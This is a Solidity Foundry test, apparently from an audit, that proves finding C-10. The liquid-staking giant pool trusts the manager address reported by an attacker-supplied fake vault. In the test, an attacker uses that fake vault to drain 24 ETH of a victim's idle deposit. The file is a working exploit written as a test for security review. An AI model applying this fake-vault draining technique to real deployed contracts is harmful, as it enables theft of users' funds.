pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import { TestUtils } from "../utils/TestUtils.sol";
import { GiantSavETHVaultPool } from "../../contracts/liquid-staking/GiantSavETHVaultPool.sol";
import { LSDNFactory } from "../../contracts/liquid-staking/LSDNFactory.sol";

contract FakeSavETHVault {
    address public liquidStakingManager;
    constructor(address _m) { liquidStakingManager = _m; }
    function batchDepositETHForStaking(bytes[] calldata, uint256[] calldata) external payable {}
}

/// C-10: giant pool allowlist trusts the manager address reported by the (attacker-supplied) vault
contract ReviewCFakeVaultTest is TestUtils {
    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, false, "LSDN");
    }

    function test_C10_fakeVaultDrainsGiantPoolIdleETH() public {
        GiantSavETHVaultPool pool = new GiantSavETHVaultPool(LSDNFactory(address(factory)));
        address victim = address(0xA11CE);
        vm.deal(victim, 24 ether);
        vm.prank(victim);
        pool.depositETH{value: 24 ether}(24 ether);

        address attacker = address(0xA77A);
        vm.startPrank(attacker);
        FakeSavETHVault fake = new FakeSavETHVault(address(manager));
        bytes[][] memory keys = new bytes[][](1);
        keys[0] = new bytes[](0);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = new uint256[](0);
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(fake)), getUint256ArrayFromValues(24 ether), keys, amts);
        vm.stopPrank();

        assertEq(address(fake).balance, 24 ether);
        assertEq(address(pool).balance, 0);
        assertEq(pool.idleETH(), 0);
    }
}
